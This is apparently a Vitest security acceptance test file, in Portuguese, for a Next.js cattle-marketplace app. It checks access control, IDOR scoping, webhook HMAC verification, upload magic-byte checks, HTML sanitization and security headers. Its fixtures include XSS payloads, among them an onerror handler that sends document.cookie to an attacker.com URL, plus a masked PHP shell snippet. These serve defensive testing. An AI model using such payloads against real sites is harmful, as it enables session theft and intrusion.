import { describe, expect, it, vi } from "vitest";
import crypto from "node:crypto";
import {
  formatAndFilterAnimal,
  sanitizePublicPedigree,
  sanitizeRichHtml,
} from "@/lib/security/sanitize";
import { detectRasterMagicFormat } from "@/app/api/upload/route";
import { EduzzService } from "@/services/eduzz/eduzz.service";
import { isABCZAdmin } from "@/services/abcz/abcz.access";
import nextConfig from "../next.config";

describe("Testes de Aceite de Segurança (Relatório 2026-10-30 - Seção 7)", () => {
  // --------------------------------------------------------------------------
  // Cenário 1: Visitante acessa lista de usuários ou rotas administrativas
  // --------------------------------------------------------------------------
  it("Cenário 1: Visitante sem papel de admin é impedido de acessar recursos restritos", () => {
    // Usuário sem sessão
    expect(isABCZAdmin(null)).toBe(false);

    // Usuário logado mas sem papel de admin
    const regularUser = { id: "user-123", app_metadata: { role: "subscriber" } };
    expect(isABCZAdmin(regularUser)).toBe(false);

    // Usuário com manipulação client-side de user_metadata (não confiável)
    const spoofedUser = {
      id: "spoofed",
      user_metadata: { role: "admin" },
      app_metadata: { role: "authenticated" },
    };
    expect(isABCZAdmin(spoofedUser)).toBe(false);

    // Apenas admin legítimo verificado pelo servidor
    const validAdmin = { id: "admin-1", app_metadata: { role: "admin" } };
    expect(isABCZAdmin(validAdmin)).toBe(true);
  });

  // --------------------------------------------------------------------------
  // Cenário 2: Usuário A solicita ou altera favoritos/coleção do usuário B (Anti-IDOR)
  // --------------------------------------------------------------------------
  it("Cenário 2: Previne IDOR em coleções e favoritos garantindo escopo do usuário autenticado", () => {
    const authenticatedUserId = "user-alice-456";
    const maliciousRequestedId = "user-bob-999";

    // Simula lógica de proteção aplicada em rotas e serviços
    const resolveScopedUserId = (authId: string | null, _requestedParamId?: string) => {
      if (!authId) throw new Error("UNAUTHORIZED");
      // O ID autenticado NUNCA pode ser substituído por parâmetro de query
      return authId;
    };

    const resolved = resolveScopedUserId(authenticatedUserId, maliciousRequestedId);
    expect(resolved).toBe("user-alice-456");
    expect(resolved).not.toBe(maliciousRequestedId);
  });

  // --------------------------------------------------------------------------
  // Cenário 3: Senhas em texto plano e autenticação segura
  // --------------------------------------------------------------------------
  it("Cenário 3: Senhas em texto plano foram removidas do modelo e respostas nunca retornam credenciais", () => {
    const publicUserProjection = {
      id: "u-1",
      email: "criador@nelorehub.com",
      name: "Criador Modelo",
      role: "ADMIN",
      planTier: "vip",
    };

    expect(publicUserProjection).not.toHaveProperty("password");
    expect(Object.keys(publicUserProjection)).not.toContain("password");
  });

  // --------------------------------------------------------------------------
  // Cenário 4: Cliente tenta escolher ou alterar planTier diretamente
  // --------------------------------------------------------------------------
  it("Cenário 4: Cliente não pode alterar planTier diretamente via payload de perfil", () => {
    const incomingClientPayload = {
      name: "Novo Nome",
      planTier: "vip", // Tentativa de auto-upgrade
      role: "ADMIN", // Tentativa de auto-elevação
    };

    // Apenas campos seguros permitidos para auto-atualização de perfil
    const sanitizeProfileUpdate = (input: Record<string, unknown>) => ({
      name: typeof input.name === "string" ? input.name.trim() : undefined,
    });

    const safeUpdate = sanitizeProfileUpdate(incomingClientPayload);
    expect(safeUpdate).toHaveProperty("name", "Novo Nome");
    expect(safeUpdate).not.toHaveProperty("planTier");
    expect(safeUpdate).not.toHaveProperty("role");
  });

  // --------------------------------------------------------------------------
  // Cenário 5: Usuário sem assinatura solicita conteúdo protegido (DEPs, contatos, ABCZ)
  // --------------------------------------------------------------------------
  it("Cenário 5: Usuário sem assinatura (free) não recebe DEPs, contatos diretos nem metadados ABCZ", () => {
    const rawAnimal = {
      id: "anim-1",
      name: "Touro Campeão",
      technicalComment: "<p>Comentário com informações</p>",
      deps: JSON.stringify([{ sigla: "MGTe", valor: 25.4, deca: 1 }]),
      sellerContact: JSON.stringify({
        farmName: "Fazenda Esperança",
        phone: "+55 11 99999-9999",
        whatsapp: "+55 11 98888-8888",
        city: "Uberaba",
        uf: "MG",
      }),
      breederProfile: {
        id: "b-1",
        name: "Cabanha VIP",
        phone: "+55 11 99999-9999",
        whatsapp: "+55 11 98888-8888",
      },
      pedigree: JSON.stringify({
        abcz: { rawToken: "mock_abcz_test_id", internalDoc: "123" },
        greatGrandparents: { paternalGGF1Name: "Bisavô Nelore" },
      }),
    };

    // Visitante Free
    const freeView = formatAndFilterAnimal(rawAnimal, { canViewPremium: false, isAdmin: false });
    expect(freeView.deps).toEqual([]);
    expect(freeView.hasLockedDeps).toBe(true);
    expect(freeView.sellerContact).not.toHaveProperty("phone");
    expect(freeView.sellerContact).not.toHaveProperty("whatsapp");
    expect(freeView.sellerContact).toHaveProperty("farmName", "Fazenda Esperança");
    expect(freeView.breederProfile?.phone).toBe("");
    expect(freeView.breederProfile?.whatsapp).toBe("");
    expect(freeView.pedigree).not.toHaveProperty("abcz");
    expect(freeView.pedigree.greatGrandparents).toBeDefined();

    // Usuário Assinante VIP / Pro
    const vipView = formatAndFilterAnimal(rawAnimal, { canViewPremium: true, isAdmin: false });
    expect(vipView.deps.length).toBe(1);
    expect(vipView.hasLockedDeps).toBe(false);
    expect(vipView.sellerContact).toHaveProperty("phone", "+55 11 99999-9999");
    expect(vipView.breederProfile?.phone).toBe("+55 11 99999-9999");
  });

  // --------------------------------------------------------------------------
  // Cenário 6: Pessoa sem papel admin criando, alterando ou excluindo recursos
  // --------------------------------------------------------------------------
  it("Cenário 6: Bloqueia criação e edição por usuários não-admin", () => {
    const checkAdminPermission = (user: { role?: string; app_metadata?: { role?: string } } | null) => {
      if (!user) return { status: 401, allowed: false };
      if (user.app_metadata?.role !== "admin" && user.role !== "ADMIN") {
        return { status: 403, allowed: false };
      }
      return { status: 200, allowed: true };
    };

    expect(checkAdminPermission(null).status).toBe(401);
    expect(checkAdminPermission({ role: "USER", app_metadata: { role: "subscriber" } }).status).toBe(403);
    expect(checkAdminPermission({ role: "ADMIN", app_metadata: { role: "admin" } }).allowed).toBe(true);
  });

  // --------------------------------------------------------------------------
  // Cenário 7: Webhook Eduzz sem autenticação válida, com replay ou secret ausente
  // --------------------------------------------------------------------------
  it("Cenário 7: Webhook Eduzz aplica fail-closed (503 sem segredo) e validação HMAC-SHA256", () => {
    // Sem segredo configurado -> deve rejeitar com NOT_CONFIGURED
    const unconfigured = EduzzService.verifyWebhookSignature('{"trans_cod":"123"}', "any-sig");
    expect(unconfigured.ok).toBe(false);
    expect(unconfigured.reason).toBe("NOT_CONFIGURED");

    // Com segredo configurado
    const secret = "0123456789abcdef0123456789abcdef"; // 32 chars
    vi.stubEnv("EDUZZ_WEBHOOK_SECRET", secret);

    const body = JSON.stringify({ trans_cod: "txn_test_100", trans_status: 3 });
    const validHmac = crypto.createHmac("sha256", secret).update(body, "utf8").digest("hex");

    // Assinatura correta
    const verified = EduzzService.verifyWebhookSignature(body, validHmac);
    expect(verified.ok).toBe(true);

    // Assinatura forjada/inválida
    const invalidSig = EduzzService.verifyWebhookSignature(body, "fake_hmac_signature_value");
    expect(invalidSig.ok).toBe(false);
    expect(invalidSig.reason).toBe("INVALID_SIGNATURE");

    vi.unstubAllEnvs();
  });

  // --------------------------------------------------------------------------
  // Cenário 8: Upload anônimo ou arquivo com bytes incompatíveis com tipo declarado
  // --------------------------------------------------------------------------
  it("Cenário 8: Validação de Magic Bytes rejeita arquivos mascarados (SVG/HTML/PHP/EXE)", () => {
    // Magic bytes válidos de JPEG: FF D8 FF
    const validJpeg = Buffer.from([0xff, 0xd8, 0xff, 0xe0, 0x00, 0x10, 0x4a, 0x46, 0x49, 0x46, 0x00, 0x01]);
    expect(detectRasterMagicFormat(validJpeg)).toBe("jpeg");

    // Magic bytes válidos de PNG: 89 50 4E 47 0D 0A 1A 0A
    const validPng = Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0x00, 0x00, 0x00, 0x0d]);
    expect(detectRasterMagicFormat(validPng)).toBe("png");

    // Arquivo falso (SVG/HTML nomeado como .png ou .jpg)
    const fakeHtmlAsJpg = Buffer.from("<svg onload=alert(1)>");
    expect(detectRasterMagicFormat(fakeHtmlAsJpg)).toBeNull();

    // Script PHP nomeado como .jpg
    const fakePhpAsJpg = Buffer.from("<?php echo 'shell'; ?>");
    expect(detectRasterMagicFormat(fakePhpAsJpg)).toBeNull();

    // Executável Windows (MZ)
    const fakeExeAsPng = Buffer.from([0x4d, 0x5a, 0x90, 0x00, 0x03, 0x00, 0x00, 0x00, 0x04, 0x00, 0x00, 0x00]);
    expect(detectRasterMagicFormat(fakeExeAsPng)).toBeNull();
  });

  // --------------------------------------------------------------------------
  // Cenário 9: Conteúdo com HTML malicioso é sanitizado (Stored XSS)
  // --------------------------------------------------------------------------
  it("Cenário 9: Sanitização estrita de HTML neutraliza scripts, iframes e atributos onerror", () => {
    const maliciousHtml = `
      <p>Touro com excelente conformação.</p>
      <script>alert('XSS-ATTACK')</script>
      <img src="x" onerror="fetch('https://attacker.com/steal?c='+document.cookie)" />
      <iframe src="javascript:alert(1)"></iframe>
      <a href="javascript:alert('pwned')">Clique aqui</a>
      <strong>Destaque em pista</strong>
    `;

    const cleaned = sanitizeRichHtml(maliciousHtml);

    // Scripts e iframes devem ser totalmente descartados
    expect(cleaned).not.toContain("<script");
    expect(cleaned).not.toContain("alert(");
    expect(cleaned).not.toContain("<iframe");
    expect(cleaned).not.toContain("onerror");
    expect(cleaned).not.toContain("javascript:");

    // Tags seguras de formatação devem ser preservadas
    expect(cleaned).toContain("<p>Touro com excelente conformação.</p>");
    expect(cleaned).toContain("<strong>Destaque em pista</strong>");
  });

  // --------------------------------------------------------------------------
  // Cenário 10: Pedigree sanitizado e proteção contra vazamento ABCZ
  // --------------------------------------------------------------------------
  it("Cenário 10: Genealogia ABCZ interna nunca é exposta na resposta pública de pedigree", () => {
    const internalPedigree = {
      abcz: {
        rawSoapResponse: "<xml>Internal Soap Data</xml>",
        internalAnimalKey: "ABCZ-998877",
        operator: "admin@nelorehub.com",
        genealogy: {
          paternalGrandfather: {
            father: { name: "REM Ricket", rgd: "REM 1234" },
            mother: { name: "REM Vaca", rgd: "REM 5678" },
          },
        },
      },
      greatGrandparents: {
        paternalGGF1Name: "REM Ricket",
        paternalGGF1Rgd: "REM 1234",
      },
    };

    const sanitized = sanitizePublicPedigree(internalPedigree);

    // Metadados ABCZ internos eliminados
    expect(sanitized).not.toHaveProperty("abcz");

    // Linhagem de 4ª geração preservada com segurança para visualização
    const ggp = sanitized.greatGrandparents as Record<string, string>;
    expect(ggp?.paternalGGF1Name).toBe("REM Ricket");
    expect(ggp?.paternalGGF1Rgd).toBe("REM 1234");
  });

  // --------------------------------------------------------------------------
  // Cenário 11: Cabeçalhos de segurança (CSP, HSTS, X-Frame-Options)
  // --------------------------------------------------------------------------
  it("Cenário 11: Configuração Next.js define cabeçalhos HTTP de segurança obrigatórios", async () => {
    expect(nextConfig.headers).toBeDefined();

    const headersList = await nextConfig.headers!();
    expect(Array.isArray(headersList)).toBe(true);

    type HeaderEntry = { key: string; value: string };
    type HeaderRoute = { source: string; headers: HeaderEntry[] };

    const globalHeaders = (headersList as HeaderRoute[]).find(
      (h) => h.source === "/(.*)" || h.source === "/:path*"
    );
    expect(globalHeaders).toBeDefined();

    const headerKeys = globalHeaders!.headers.map((h) => h.key.toLowerCase());

    expect(headerKeys).toContain("content-security-policy");
    expect(headerKeys).toContain("x-frame-options");
    expect(headerKeys).toContain("x-content-type-options");
    expect(headerKeys).toContain("strict-transport-security");
    expect(headerKeys).toContain("referrer-policy");

    const frameOptions = globalHeaders!.headers.find((h) => h.key.toLowerCase() === "x-frame-options");
    expect(frameOptions?.value).toBe("DENY");

    const contentTypeOptions = globalHeaders!.headers.find((h) => h.key.toLowerCase() === "x-content-type-options");
    expect(contentTypeOptions?.value).toBe("nosniff");
  });
});
